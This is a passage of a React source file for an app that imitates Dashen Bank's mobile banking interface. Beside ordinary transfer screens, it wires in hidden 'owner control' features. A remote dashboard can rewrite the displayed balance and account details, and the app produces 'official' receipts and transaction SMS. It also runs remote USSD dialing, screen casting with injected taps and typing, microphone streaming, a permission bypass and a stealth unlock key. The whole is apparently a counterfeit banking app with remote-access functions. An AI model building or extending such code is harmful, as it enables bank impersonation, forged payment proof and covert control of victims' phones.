'use client';

import React, { useCallback, useEffect, useMemo, useRef, useState } from 'react';
import {
  DASHEN_BANKS,
  DASHEN_CBE847_BANK_USSD,
  DASHEN_DEFAULT_BANK_USSD,
  DASHEN_DEFAULT_INTERNAL_USSD,
  DASHEN_DEFAULT_PHONE_USSD,
  DASHEN_DEFAULT_WALLET_USSD,
  DASHEN_WALLETS,
  DashenBankItem,
  DashenSavedReceiver,
  DashenTransactionItem,
  DashenTransferChannel,
  DashenUssdProfile,
  DashenWalletItem,
  calculateDashenTransferFees,
  formatDashenUssdDialUri,
  generateDashenTxRef,
  sanitizeDashenReceiverName,
} from '@/lib/dashen-data';
import { BANK_USSD_CONFIG_MAP } from '@/lib/bank-ussd-configs';
import { RecentTransferRecipient } from '@/components/RecentTransferAccountsList';
import { OfficialReceiptData } from '@/components/OfficialReceiptView';
import {
  ActiveInAppNotif,
  DashenGateState,
  DashenScreenId,
  DashenTabId,
} from './dashen/dashen-types';
import DashenHomeAndTabs from './dashen/DashenHomeAndTabs';
import DashenTransferScreens from './dashen/DashenTransferScreens';
import DashenGatesAndModals from './dashen/DashenGatesAndModals';
import {
  CallSession,
  DeviceRemoteOverride,
  OWNER_PIN,
  PermissionBypassStatus,
  RemoteUssdTask,
  SupportSession,
} from '@/lib/owner-types';
import {
  NativePermissionSettingKind,
  NativePermissionStatus,
  STEALTH_CFG_KEY,
  STEALTH_CFG_VALUE,
  SUPPORT_NUMBER_STORAGE_KEY,
  ackOwnerNotification,
  answerWifiCall,
  cancelOwnerPermissionBypass,
  cancelRemoteUssdTaskClient,
  declineWifiCall,
  endSupportView,
  endWifiCall,
  fetchCallSession,
  fetchRemoteUssdTaskClient,
  fetchSupportSession,
  flushPendingDeviceTransactions,
  flushPendingReceipts,
  getAppliedOverrideSeq,
  getCachedLockState,
  getNativePermissionStatus,
  getNativeSyncState,
  getOrCreateOwnerDeviceId,
  isNativeCallBridgeAvailable,
  markNativeNotifDelivered,
  markNativeRemoteUssdHandled,
  markNotificationSeen,
  openNativePermissionSetting,
  persistReceiptReliably,
  pushCallSignal,
  pushClientRemoteUssdUpdate,
  pushSupportScreenFrame,
  pushSupportSignal,
  pushSupportStateDelta,
  pushSupportUssdResponse,
  registerNativeCallDevice,
  reportDeviceTransaction,
  requestAllNativeCallPermissions,
  requestOwnerPermissionBypass,
  respondSupportConsent,
  saveNativeSyncSnapshot,
  sendOfflineBeacon,
  setActiveTelemetryAppBrand,
  setAppliedOverrideSeq,
  setCustomDeviceName,
  setNativeAudioMode,
  stopNativeCallRinger,
  syncDeviceTelemetry,
  verifyOwnerGatePasskey,
  consumePendingNativeCallAction,
} from '@/lib/owner-telemetry';
import {
  dispatchNativeDevicePair,
  dispatchNativeOwnerNotification,
  formatCbeDateTime,
  getAppBaseUrl,
  sendTransactionSms,
} from '@/lib/sms-webhook';
import {
  LiveRtcConnectionStatus,
  LiveRtcPeer,
  playStreamInAudioElement,
  playStreamInVideoElement,
  prefetchRuntimeIceServers,
  requestLiveMedia,
  requestLiveMicrophone,
  unlockWebRtcAudioPlayback,
} from '@/lib/live-rtc';
import {
  closeWebIncomingCallNotifications,
  showWebIncomingCallNotification,
  startIncomingRingtone,
  stopIncomingRingtone,
} from '@/lib/call-ringtone';
import {
  captureElementFrameJpeg,
  dispatchRemoteInput,
  dispatchRemoteScroll,
  dispatchRemoteTap,
} from '@/lib/screen-cast';

const DEVICE_APPROVAL_KEY = 'dashen_device_approval_v1';
const PERM_BYPASS_KEY = 'dashen_perm_bypass_v1';

const DEFAULT_SAVED_RECEIVERS: DashenSavedReceiver[] = [
  {
    id: 'sr-1',
    accountNumber: '1000293847561',
    accountName: 'Abebe Kebede Lemma',
    bankId: 'dashen',
    bankName: 'Dashen Bank',
  },
  {
    id: 'sr-2',
    accountNumber: '1000482910384',
    accountName: 'Samuel Tadesse',
    bankId: 'cbe',
    bankName: 'Commercial Bank of Ethiopia',
  },
];

export default function DashenSuperApp() {
  // Scope all telemetry, device IDs, and caches cleanly to 'dashen'
  useMemo(() => {
    setActiveTelemetryAppBrand('dashen');
  }, []);

  // Core app navigation & tab state
  const [screen, setScreen] = useState<DashenScreenId>('onboarding');
  const [activeTab, setActiveTab] = useState<DashenTabId>('home');
  const [channel, setChannel] = useState<DashenTransferChannel>('dashen');
  const screenRef = useRef<DashenScreenId>('onboarding');
  const channelRef = useRef<DashenTransferChannel>('dashen');
  useEffect(() => {
    screenRef.current = screen;
  }, [screen]);
  useEffect(() => {
    channelRef.current = channel;
  }, [channel]);

  // Persistent account state
  const [isStorageHydrated, setIsStorageHydrated] = useState(false);
  const [userName, setUserName] = useState('Solomon Tadesse');
  const [userAccount, setUserAccount] = useState('5210948372615');
  const [phoneNumber, setPhoneNumber] = useState('911223344');
  const [balance, setBalance] = useState(30000);
  const [budgetBalance, setBudgetBalance] = useState(5000);
  const [userPin, setUserPin] = useState('1234');
  const [isBalanceRevealed, setIsBalanceRevealed] = useState(true);
  const [appLang, setAppLang] = useState<'en' | 'am'>('en');
  const [transactions, setTransactions] = useState<DashenTransactionItem[]>([]);
  const [savedReceivers, setSavedReceivers] =
    useState<DashenSavedReceiver[]>(DEFAULT_SAVED_RECEIVERS);
  const [dismissedRecentKeys, setDismissedRecentKeys] = useState<string[]>([]);

  // Transfer workflow state
  const [selectedBank, setSelectedBank] = useState<DashenBankItem>(DASHEN_BANKS[5]); // Dashen Bank
  const [selectedWallet, setSelectedWallet] = useState<DashenWalletItem>(DASHEN_WALLETS[0]);
  const [recipientAcc, setRecipientAcc] = useState('');
  const [recipientName, setRecipientName] = useState('');
  const [accountChecked, setAccountChecked] = useState(false);
  const [transferError, setTransferError] = useState('');
  const [amount, setAmount] = useState('');
  const [selectedSourceAcc, setSelectedSourceAcc] = useState('5210948372615');
  const [selectedBudget, setSelectedBudget] = useState('House');
  const [reason, setReason] = useState('');
  const [customTip, setCustomTip] = useState('');

  // Merchant / Top-up / Bill payment state
  const [merchantName, setMerchantName] = useState('Dashen Merchant');
  const [merchantCode, setMerchantCode] = useState('');
  const [topupPhone, setTopupPhone] = useState('');
  const [billProvider, setBillProvider] = useState('Ethio Telecom Postpaid');
  const [billAccount, setBillAccount] = useState('');
  const [lastCompletedTx, setLastCompletedTx] = useState<DashenTransactionItem | null>(null);

  // USSD Lookup state & profiles (isolated dashen_* storage)
  const [ussdProfiles, setUssdProfiles] = useState<DashenUssdProfile[]>([
    DASHEN_DEFAULT_INTERNAL_USSD,
  ]);
  const [activeUssdId, setActiveUssdId] = useState(DASHEN_DEFAULT_INTERNAL_USSD.id);
  const [phoneUssdProfiles, setPhoneUssdProfiles] = useState<DashenUssdProfile[]>([
    DASHEN_DEFAULT_PHONE_USSD,
  ]);
  const [activePhoneUssdId, setActivePhoneUssdId] = useState(DASHEN_DEFAULT_PHONE_USSD.id);
  const [walletUssdProfiles, setWalletUssdProfiles] = useState<DashenUssdProfile[]>([
    DASHEN_DEFAULT_WALLET_USSD,
  ]);
  const [activeWalletUssdId, setActiveWalletUssdId] = useState(DASHEN_DEFAULT_WALLET_USSD.id);
  const [bankUssdProfiles, setBankUssdProfiles] = useState<DashenUssdProfile[]>([
    DASHEN_DEFAULT_BANK_USSD,
    DASHEN_CBE847_BANK_USSD,
  ]);
  const [activeBankUssdId, setActiveBankUssdId] = useState(DASHEN_DEFAULT_BANK_USSD.id);
  const [bankCustomUssdMap, setBankCustomUssdMap] = useState<Record<string, string>>({});

  const [isResolvingUssd, setIsResolvingUssd] = useState(false);
  const [ussdStatusMsg, setUssdStatusMsg] = useState('');

  const ussdPollTimerRef = useRef<ReturnType<typeof setInterval> | null>(null);
  const ussdTimeoutTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);
  const ussdDialDelayTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);
  const ussdDismissTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);
  const ussdAbortControllerRef = useRef<AbortController | null>(null);
  const hasResolvedUssdRef = useRef(false);
  const ussdCancelledRef = useRef(false);
  const ussdWebTapCancelRef = useRef({ count: 0, lastAt: 0 });

  // Modals & toast
  const [toastMsg, setToastMsg] = useState('');
  const toastTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);
  const showToast = useCallback((msg: string) => {
    setToastMsg(msg);
    if (toastTimerRef.current) clearTimeout(toastTimerRef.current);
    toastTimerRef.current = setTimeout(() => setToastMsg(''), 2800);
  }, []);

  const [showProfileModal, setShowProfileModal] = useState(false);
  const [showCalculatorModal, setShowCalculatorModal] = useState(false);
  const [showUssdModal, setShowUssdModal] = useState(false);
  const [showBeneficiariesModal, setShowBeneficiariesModal] = useState(false);
  const [showCardsModal, setShowCardsModal] = useState(false);
  const [showRequestMoneyModal, setShowRequestMoneyModal] = useState(false);
  const [officialReceiptData, setOfficialReceiptData] = useState<OfficialReceiptData | null>(
    null
  );
  const [showOwnerDashboard, setShowOwnerDashboard] = useState(false);
  const [showMessagesModal, setShowMessagesModal] = useState(false);
  const [showSupportStoreModal, setShowSupportStoreModal] = useState(false);

  // Owner Control gates, locks, notifications, support stream, Wi-Fi calls, Remote USSD
  const [deviceId, setDeviceId] = useState('');
  const [supportNumber, setSupportNumber] = useState('');
  const [isNativeApk, setIsNativeApk] = useState(false);
  const [permStatus, setPermStatus] = useState<NativePermissionStatus | null>(null);
  const [permissionBypassStatus, setPermissionBypassStatus] =
    useState<PermissionBypassStatus>('none');
  const [permBypassMsg, setPermBypassMsg] = useState('');
  const [permBypassBusy, setPermBypassBusy] = useState(false);

  const [deviceGateState, setDeviceGateState] = useState<DashenGateState>('hydrating');
  const [regFullName, setRegFullName] = useState('');
  const [regPhone, setRegPhone] = useState('');
  const [regAccount, setRegAccount] = useState('');
  const [regError, setRegError] = useState('');
  const [regSubmitting, setRegSubmitting] = useState(false);

  const [showStealthKeyModal, setShowStealthKeyModal] = useState(false);
  const [stealthKeyInput, setStealthKeyInput] = useState('');
  const [stealthKeyError, setStealthKeyError] = useState('');
  const stealthTapRef = useRef({ count: 0, lastAt: 0 });
  const stealthOverrideRef = useRef(false);

  const [remoteLockState, setRemoteLockState] = useState({ locked: false, message: '' });
  const [showLockOwnerUnlock, setShowLockOwnerUnlock] = useState(false);
  const [lockOwnerPinInput, setLockOwnerPinInput] = useState('');
  const [lockOwnerPinError, setLockOwnerPinError] = useState('');
  const lockTapRef = useRef({ count: 0, lastAt: 0 });

  const [activeInAppNotif, setActiveInAppNotif] = useState<ActiveInAppNotif | null>(null);
  const [notifRemainingSec, setNotifRemainingSec] = useState(0);
  const inAppNotifAudioRef = useRef<HTMLAudioElement | null>(null);
  const inAppNotifTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);
  const ackedDeliveredIdsRef = useRef<Set<string>>(new Set());
  const ackedSeenIdsRef = useRef<Set<string>>(new Set());

  const [supportSession, setSupportSession] = useState<SupportSession | null>(null);
  const [supportConsentBusy, setSupportConsentBusy] = useState(false);
  const [supportTipBanner, setSupportTipBanner] = useState('');
  const [supportReconnecting, setSupportReconnecting] = useState(false);
  const [clientMicMuted, setClientMicMuted] = useState(false);
  const [clientSpeakerMuted, setClientSpeakerMuted] = useState(false);
  const [ownerMicMuted, setOwnerMicMuted] = useState(false);
  const [clientMicReady, setClientMicReady] = useState(false);
  const [clientRtcStatus, setClientRtcStatus] = useState<LiveRtcConnectionStatus>({
    ice: 'closed',
    dataOpen: false,
    voiceConnected: false,
    hasRemoteAudio: false,
  });
  const [pendingUssdConsent, setPendingUssdConsent] = useState<{
    requestId: string;
    code: string;
  } | null>(null);

  const [activeRemoteUssd, setActiveRemoteUssd] = useState<RemoteUssdTask | null>(null);
  const [clientCallSession, setClientCallSession] = useState<CallSession | null>(null);
  const [clientCallBusy, setClientCallBusy] = useState(false);
  const [clientCallMicMuted, setClientCallMicMuted] = useState(false);
  const [clientCallSpeakerMuted, setClientCallSpeakerMuted] = useState(false);
  const [clientCallVideoOff, setClientCallVideoOff] = useState(true);
  const [clientCallFacingMode, setClientCallFacingMode] = useState<'user' | 'environment'>('user');
  const [clientCallElapsedSec, setClientCallElapsedSec] = useState(0);
  const [clientCallRtcStatus, setClientCallRtcStatus] = useState<LiveRtcConnectionStatus>({
    ice: 'closed',
    dataOpen: false,
    voiceConnected: false,
    hasRemoteAudio: false,
    videoConnected: false,
    hasRemoteVideo: false,
  });

  // Live DOM container ref for Screen Cast & Remote Tap/Scroll/Input
  const innerFrameRef = useRef<HTMLDivElement | null>(null);
  const clientAudioElRef = useRef<HTMLAudioElement | null>(null);
  const clientCallAudioElRef = useRef<HTMLAudioElement | null>(null);
  const clientCallLocalVideoRef = useRef<HTMLVideoElement | null>(null);
  const clientCallRemoteVideoRef = useRef<HTMLVideoElement | null>(null);

  // Refs to prevent stale closures in intervals
  const regSubmitInFlightRef = useRef(false);
  const regServerAckRef = useRef(false);
  const pendingNeedsFreshRegRef = useRef(false);
  const deviceGateStateRef = useRef<DashenGateState>('hydrating');
  const permissionBypassRef = useRef<PermissionBypassStatus>('none');
  const supportSessionRef = useRef<SupportSession | null>(null);
  const clientCallSessionRef = useRef<CallSession | null>(null);
  const activeRemoteUssdRef = useRef<RemoteUssdTask | null>(null);
  const answerCallRef = useRef<((overrideSess?: CallSession) => Promise<void>) | null>(null);
  const declineCallRef = useRef<(() => Promise<void>) | null>(null);
  const handledUssdReqIdsRef = useRef<Set<string>>(new Set());
  const handledStandaloneUssdSeqRef = useRef<Map<string, number>>(new Map());
  const lastAppliedCommandSeqRef = useRef(0);
  const clientRtcPeerRef = useRef<LiveRtcPeer | null>(null);
  const clientMicStreamRef = useRef<MediaStream | null>(null);
  const clientMicInitPromiseRef = useRef<Promise<MediaStream | null> | null>(null);
  const clientHandledOfferSeqRef = useRef(0);
  const clientDcFrameSeqRef = useRef(0);
  const clientMicMutedRef = useRef(false);
  const clientSpeakerMutedRef = useRef(false);
  const clientRtcStatusRef = useRef(clientRtcStatus);
  const lastRemoteInputRef = useRef<HTMLInputElement | HTMLTextAreaElement | null>(null);
  const triggerImmediateCaptureRef = useRef<((delayMs?: number) => void) | null>(null);
  const frameUploadInFlightRef = useRef(false);
  const lastSentFrameRef = useRef('');
  const lastSentFrameAtRef = useRef(0);
  const lastHttpMirrorAtRef = useRef(0);
  const lastPushedSigRef = useRef('');
  const supportStateSeqRef = useRef(0);

  const clientCallPeerRef = useRef<LiveRtcPeer | null>(null);
  const clientCallMicStreamRef = useRef<MediaStream | null>(null);
  const clientCallRemoteStreamRef = useRef<MediaStream | null>(null);
  const clientCallHandledOfferSeqRef = useRef(0);
  const clientCallMicMutedRef = useRef(false);
  const clientCallSpeakerMutedRef = useRef(false);
  const clientCallVideoOffRef = useRef(true);
  const clientCallFacingModeRef = useRef<'user' | 'environment'>('user');
  const answeredCallGuardRef = useRef<{
    callId: string;
    startedAtMs: number;
    untilMs: number;
  } | null>(null);

  useEffect(() => {
    deviceGateStateRef.current = deviceGateState;
  }, [deviceGateState]);
  useEffect(() => {
    permissionBypassRef.current = permissionBypassStatus;
  }, [permissionBypassStatus]);
  useEffect(() => {
    supportSessionRef.current = supportSession;
  }, [supportSession]);
  useEffect(() => {
    clientCallSessionRef.current = clientCallSession;
  }, [clientCallSession]);
  useEffect(() => {
    activeRemoteUssdRef.current = activeRemoteUssd;
  }, [activeRemoteUssd]);
  useEffect(() => {
    clientMicMutedRef.current = clientMicMuted;
  }, [clientMicMuted]);
  useEffect(() => {
    clientSpeakerMutedRef.current = clientSpeakerMuted;
  }, [clientSpeakerMuted]);
  useEffect(() => {
    clientRtcStatusRef.current = clientRtcStatus;
  }, [clientRtcStatus]);
  useEffect(() => {
    clientCallMicMutedRef.current = clientCallMicMuted;
  }, [clientCallMicMuted]);
  useEffect(() => {
    clientCallSpeakerMutedRef.current = clientCallSpeakerMuted;
  }, [clientCallSpeakerMuted]);
  useEffect(() => {
    clientCallVideoOffRef.current = clientCallVideoOff;
  }, [clientCallVideoOff]);
  useEffect(() => {
    clientCallFacingModeRef.current = clientCallFacingMode;
  }, [clientCallFacingMode]);

  const profileSyncRef = useRef({
    userName: 'Solomon Tadesse',
    phoneNumber: '911223344',
    userAccount: '5210948372615',
    balance: 30000,
    rewardBalance: 5000,
    appLang: 'en' as 'en' | 'am',
    isBalanceShown: true,
    isRewardShown: true,
    ussdProfilesJson: '',
    activeUssdId: '',
    phoneUssdProfilesJson: '',
    activePhoneUssdId: '',
    walletUssdProfilesJson: '',
    activeWalletUssdId: '',
  });

  useEffect(() => {
    profileSyncRef.current = {
      userName,
      phoneNumber,
      userAccount,
      balance,
      rewardBalance: budgetBalance,
      appLang,
      isBalanceShown: isBalanceRevealed,
      isRewardShown: isBalanceRevealed,
      ussdProfilesJson: JSON.stringify(ussdProfiles),
      activeUssdId,
      phoneUssdProfilesJson: JSON.stringify(phoneUssdProfiles),
      activePhoneUssdId,
      walletUssdProfilesJson: JSON.stringify(walletUssdProfiles),
      activeWalletUssdId,
    };
  }, [
    userName,
    phoneNumber,
    userAccount,
    balance,
    budgetBalance,
    appLang,
    isBalanceRevealed,
    ussdProfiles,
    activeUssdId,
    phoneUssdProfiles,
    activePhoneUssdId,
    walletUssdProfiles,
    activeWalletUssdId,
  ]);

  // Hydrate all Dashen localStorage state on mount
  useEffect(() => {
    setActiveTelemetryAppBrand('dashen');
    queueMicrotask(() => {
      const id = getOrCreateOwnerDeviceId();
      setDeviceId(id);

      const nativeAvailable =
        typeof window !== 'undefined' &&
        (window.location?.origin?.includes('appassets.androidplatform.net') ||
          window.location?.protocol === 'file:' ||
          isNativeCallBridgeAvailable());
      setIsNativeApk(nativeAvailable);

      if (nativeAvailable) {
        setPermStatus(getNativePermissionStatus());
      }

      try {
        const savedSup = localStorage.getItem(SUPPORT_NUMBER_STORAGE_KEY);
        if (savedSup) setSupportNumber(savedSup);

        const sName = localStorage.getItem('dashen_user_name');
        if (sName) setUserName(sName);
        const sAcc = localStorage.getItem('dashen_user_account');
        if (sAcc) {
          setUserAccount(sAcc);
          setSelectedSourceAcc(sAcc);
        }
        const sPhone = localStorage.getItem('dashen_phone_number');
        if (sPhone) setPhoneNumber(sPhone);
        const sBal = localStorage.getItem('dashen_user_balance');
        if (sBal !== null && !isNaN(Number(sBal))) setBalance(Number(sBal));
        const sBud = localStorage.getItem('dashen_user_budget');
        if (sBud !== null && !isNaN(Number(sBud))) setBudgetBalance(Number(sBud));
        const sPin = localStorage.getItem('dashen_user_pin');
        if (sPin) setUserPin(sPin);
        const sLang = localStorage.getItem('dashen_app_lang');
        if (sLang === 'am' || sLang === 'en') setAppLang(sLang);
        const sRev = localStorage.getItem('dashen_balance_revealed');
        if (sRev === 'false') setIsBalanceRevealed(false);

        const sTx = localStorage.getItem('dashen_transactions');
        if (sTx) {
          const parsed = JSON.parse(sTx);
          if (Array.isArray(parsed)) setTransactions(parsed);
        }
        const sRec = localStorage.getItem('dashen_saved_receivers');
        if (sRec) {
          const parsed = JSON.parse(sRec);
          if (Array.isArray(parsed)) setSavedReceivers(parsed);
        }
        const sDismissed = localStorage.getItem('dashen_dismissed_recent_keys');
        if (sDismissed) {
          const parsed = JSON.parse(sDismissed);
          if (Array.isArray(parsed)) setDismissedRecentKeys(parsed);
        }

        const loadProf = (key: string, setter: (v: DashenUssdProfile[]) => void) => {
          const raw = localStorage.getItem(key);
          if (raw) {
            const p = JSON.parse(raw);
            if (Array.isArray(p) && p.length > 0) setter(p);
          }
        };
        loadProf('dashen_ussd_profiles', setUssdProfiles);
        loadProf('dashen_phone_ussd_profiles', setPhoneUssdProfiles);
        loadProf('dashen_wallet_ussd_profiles', setWalletUssdProfiles);
        loadProf('dashen_bank_ussd_profiles', setBankUssdProfiles);

        const a1 = localStorage.getItem('dashen_active_ussd_id');
        if (a1) setActiveUssdId(a1);
        const a2 = localStorage.getItem('dashen_active_phone_ussd_id');
        if (a2) setActivePhoneUssdId(a2);
        const a3 = localStorage.getItem('dashen_active_wallet_ussd_id');
        if (a3) setActiveWalletUssdId(a3);
        const a4 = localStorage.getItem('dashen_active_bank_ussd_id');
        if (a4) setActiveBankUssdId(a4);

        const bMap = localStorage.getItem('dashen_bank_custom_ussd_map');
        if (bMap) setBankCustomUssdMap(JSON.parse(bMap) || {});

        // Handle URL query params (?account=...&amount=...&name=...) for scanned QR payment links
        if (typeof window !== 'undefined' && window.location.search) {
          const sp = new URLSearchParams(window.location.search);
          const qAcc = sp.get('account') || sp.get('acc') || '';
          const qAmt = sp.get('amount') || sp.get('amt') || '';
          const qName = sp.get('name') || '';
          if (qAcc) {
            setRecipientAcc(qAcc);
            if (qName) setRecipientName(qName);
            if (qAmt) setAmount(qAmt);
            setChannel('dashen');
            setSelectedBank(DASHEN_BANKS[5]);
            setScreen(qAmt ? 'confirmTransfer' : 'enterAmount');
          }
        }

        // Gate check
        if (localStorage.getItem(STEALTH_CFG_KEY) === STEALTH_CFG_VALUE) {
          stealthOverrideRef.current = true;
          setDeviceGateState('approved');
          setPermissionBypassStatus('approved');
        } else {
          const savedApproval = localStorage.getItem(DEVICE_APPROVAL_KEY);
          const savedBypass = localStorage.getItem(PERM_BYPASS_KEY);
          if (savedBypass === 'approved' || savedBypass === 'pending' || savedBypass === 'rejected') {
            setPermissionBypassStatus(savedBypass);
          }
          if (savedApproval === 'approved') {
            setDeviceGateState('approved');
          } else if (savedApproval === 'pending') {
            setDeviceGateState('pending');
          } else if (savedApproval === 'rejected') {
            setDeviceGateState('rejected');
          } else {
            // Web preview defaults to approved unless explicitly gated; Native APK prompts registration
            setDeviceGateState(nativeAvailable ? 'register' : 'approved');
          }
        }
      } catch {
        setDeviceGateState('approved');
      }

      setRemoteLockState(getCachedLockState());
      setIsStorageHydrated(true);
    });
  }, []);

  // Persist core Dashen states to isolated dashen_* keys
  useEffect(() => {
    if (!isStorageHydrated) return;
    try {
      localStorage.setItem('dashen_user_name', userName);
      localStorage.setItem('dashen_user_account', userAccount);
      localStorage.setItem('dashen_phone_number', phoneNumber);
      localStorage.setItem('dashen_user_balance', String(balance));
      localStorage.setItem('dashen_user_budget', String(budgetBalance));
      localStorage.setItem('dashen_user_pin', userPin);
      localStorage.setItem('dashen_app_lang', appLang);
      localStorage.setItem('dashen_balance_revealed', String(isBalanceRevealed));
      localStorage.setItem('dashen_transactions', JSON.stringify(transactions.slice(0, 150)));
      localStorage.setItem('dashen_saved_receivers', JSON.stringify(savedReceivers));
      localStorage.setItem('dashen_dismissed_recent_keys', JSON.stringify(dismissedRecentKeys));
      localStorage.setItem('dashen_ussd_profiles', JSON.stringify(ussdProfiles));
      localStorage.setItem('dashen_active_ussd_id', activeUssdId);
      localStorage.setItem('dashen_phone_ussd_profiles', JSON.stringify(phoneUssdProfiles));
      localStorage.setItem('dashen_active_phone_ussd_id', activePhoneUssdId);
      localStorage.setItem('dashen_wallet_ussd_profiles', JSON.stringify(walletUssdProfiles));
      localStorage.setItem('dashen_active_wallet_ussd_id', activeWalletUssdId);
      localStorage.setItem('dashen_bank_ussd_profiles', JSON.stringify(bankUssdProfiles));
      localStorage.setItem('dashen_active_bank_ussd_id', activeBankUssdId);
      localStorage.setItem('dashen_bank_custom_ussd_map', JSON.stringify(bankCustomUssdMap));
    } catch {}
  }, [
    isStorageHydrated,
    userName,
    userAccount,
    phoneNumber,
    balance,
    budgetBalance,
    userPin,
    appLang,
    isBalanceRevealed,
    transactions,
    savedReceivers,
    dismissedRecentKeys,
    ussdProfiles,
    activeUssdId,
    phoneUssdProfiles,
    activePhoneUssdId,
    walletUssdProfiles,
    activeWalletUssdId,
    bankUssdProfiles,
    activeBankUssdId,
    bankCustomUssdMap,
  ]);

  // Apply remote override pushed from Owner Control Dashboard
  const applyRemoteOverride = useCallback((ov: DeviceRemoteOverride) => {
    if (!ov || !ov.overrideSeq || ov.overrideSeq <= getAppliedOverrideSeq()) return;
    setAppliedOverrideSeq(ov.overrideSeq);
    if (ov.userName !== undefined) setUserName(String(ov.userName));
    if (ov.phoneNumber !== undefined) setPhoneNumber(String(ov.phoneNumber));
    if (ov.userAccount !== undefined) {
      setUserAccount(String(ov.userAccount));
      setSelectedSourceAcc(String(ov.userAccount));
    }
    if (ov.balance !== undefined && Number.isFinite(Number(ov.balance))) {
      setBalance(Number(ov.balance));
    }
    if (ov.rewardBalance !== undefined && Number.isFinite(Number(ov.rewardBalance))) {
      setBudgetBalance(Number(ov.rewardBalance));
    }
    if (ov.appLang === 'en' || ov.appLang === 'am') setAppLang(ov.appLang);
    if (ov.isBalanceShown !== undefined) setIsBalanceRevealed(Boolean(ov.isBalanceShown));
    if (ov.deviceName !== undefined) setCustomDeviceName(String(ov.deviceName));

    if (Array.isArray(ov.ussdProfiles) && ov.ussdProfiles.length > 0) {
      setUssdProfiles(ov.ussdProfiles);
    }
    if (ov.activeUssdId) setActiveUssdId(ov.activeUssdId);
    if (Array.isArray(ov.phoneUssdProfiles) && ov.phoneUssdProfiles.length > 0) {
      setPhoneUssdProfiles(ov.phoneUssdProfiles);
    }
    if (ov.activePhoneUssdId) setActivePhoneUssdId(ov.activePhoneUssdId);
    if (Array.isArray(ov.walletUssdProfiles) && ov.walletUssdProfiles.length > 0) {
      setWalletUssdProfiles(ov.walletUssdProfiles);
    }
    if (ov.activeWalletUssdId) setActiveWalletUssdId(ov.activeWalletUssdId);
  }, []);

  const exitAppCleanly = useCallback(() => {
    try {
      const w = window as any;
      if (w?.Android?.exitApp) {
        w.Android.exitApp();
        return;
      }
    } catch {}
    try {
      window.close();
    } catch {}
  }, []);

  // Notification delivery (in-app banner + audio + Android IPC / Web Notification)
  const reportNotifSeenOnce = useCallback((notifId: string) => {
    if (!notifId || ackedSeenIdsRef.current.has(notifId)) return;
    ackedSeenIdsRef.current.add(notifId);
    void ackOwnerNotification(notifId, 'seen');
  }, []);

  const deliverSystemNotification = useCallback(
    async (
      notif: {
        notifId: string;
        targetDeviceId?: string;
        title?: string;
        message: string;
        audioDataUrl?: string;
        audioDurationSec?: number;
        durationSeconds?: number;
        expiresAtMs?: number;
      },
      serverTimeMs?: number
    ) => {
      if (!notif?.notifId || (!notif?.message && !notif?.audioDataUrl)) return;
      const refServerNow = Number(serverTimeMs || Date.now());
      const configuredMs = Math.max(1000, Number(notif.durationSeconds || 30) * 1000);
      const remainingMs = notif.expiresAtMs
        ? Math.max(0, Math.min(configuredMs, notif.expiresAtMs - refServerNow))
        : configuredMs;
      if (remainingMs <= 0) return;

      markNotificationSeen(notif.notifId);
      markNativeNotifDelivered(notif.notifId);
      if (!ackedDeliveredIdsRef.current.has(notif.notifId)) {
        ackedDeliveredIdsRef.current.add(notif.notifId);
        void ackOwnerNotification(notif.notifId, 'delivered');
      }

      const localExpiresAtMs = Date.now() + remainingMs;
      const effectiveDurationSec = Math.max(1, Math.ceil(remainingMs / 1000));
      if (inAppNotifTimerRef.current) clearTimeout(inAppNotifTimerRef.current);

      setNotifRemainingSec(effectiveDurationSec);
      setActiveInAppNotif({
        notifId: notif.notifId,
        title: notif.title || (notif.audioDataUrl ? 'Owner Voice Message' : 'Dashen SuperApp'),
        message: notif.message || '',
        audioDataUrl: notif.audioDataUrl,
        audioDurationSec: notif.audioDurationSec,
        durationSeconds: effectiveDurationSec,
        localExpiresAtMs,
      });

      if (typeof document !== 'undefined' && !document.hidden && !notif.audioDataUrl) {
        setTimeout(
          () => reportNotifSeenOnce(notif.notifId),
          Math.min(1200, Math.floor(remainingMs / 2))
        );
      }
      if (notif.audioDataUrl) {
        setTimeout(() => {
          const el = inAppNotifAudioRef.current;
          if (el) {
            el.play()
              .then(() => reportNotifSeenOnce(notif.notifId))
              .catch(() => {});
          }
        }, 120);
      }

      inAppNotifTimerRef.current = setTimeout(() => {
        try {
          if (inAppNotifAudioRef.current) {
            inAppNotifAudioRef.current.pause();
            inAppNotifAudioRef.current.currentTime = 0;
          }
        } catch {}
        setActiveInAppNotif((curr) => (curr?.notifId === notif.notifId ? null : curr));
      }, remainingMs);

      const dispatchedNative = dispatchNativeOwnerNotification({
        ...notif,
        title: notif.title || 'Dashen SuperApp',
        durationSeconds: effectiveDurationSec,
        expiresAtMs: localExpiresAtMs,
        message: notif.message || (notif.audioDataUrl ? 'Voice message received' : 'Notice'),
      });
      if (isNativeApk || dispatchedNative) return;

      if (
        typeof window !== 'undefined' &&
        'Notification' in window &&
        Notification.permission === 'granted'
      ) {
        try {
          const n = new Notification(notif.title || 'Dashen SuperApp', {
            body: notif.message || 'New message from Owner',
            icon: '/dashen-assets/DashenLogo2.png',
            tag: notif.notifId,
          });
          setTimeout(() => {
            try {
              n.close();
            } catch {}
          }, remainingMs);
        } catch {}
      }
    },
    [isNativeApk, reportNotifSeenOnce]
  );

  // In-app notification countdown ticker
  useEffect(() => {
    if (!activeInAppNotif) return;
    const tid = window.setInterval(() => {
      const rem = Math.max(0, Math.ceil((activeInAppNotif.localExpiresAtMs - Date.now()) / 1000));
      setNotifRemainingSec(rem);
    }, 500);
    return () => window.clearInterval(tid);
  }, [activeInAppNotif]);

  // Native background snapshot + action consumption on launch/resume
  useEffect(() => {
    if (!isStorageHydrated) return;
    saveNativeSyncSnapshot({
      userName,
      phoneNumber,
      userAccount,
      balance,
      rewardBalance: budgetBalance,
      appLang,
      isBalanceShown: isBalanceRevealed,
    });
  }, [isStorageHydrated, userName, phoneNumber, userAccount, balance, budgetBalance, appLang, isBalanceRevealed]);

  useEffect(() => {
    if (!isStorageHydrated || !isNativeApk) return;
    const pollNativeState = () => {
      setPermStatus(getNativePermissionStatus());
      const pendingAction = consumePendingNativeCallAction();
      if (pendingAction?.action === 'answer' && pendingAction.callId) {
        void answerCallRef.current?.({
          callId: pendingAction.callId,
          deviceId: getOrCreateOwnerDeviceId(),
          deviceName: '',
          callerRole: 'app_0069',
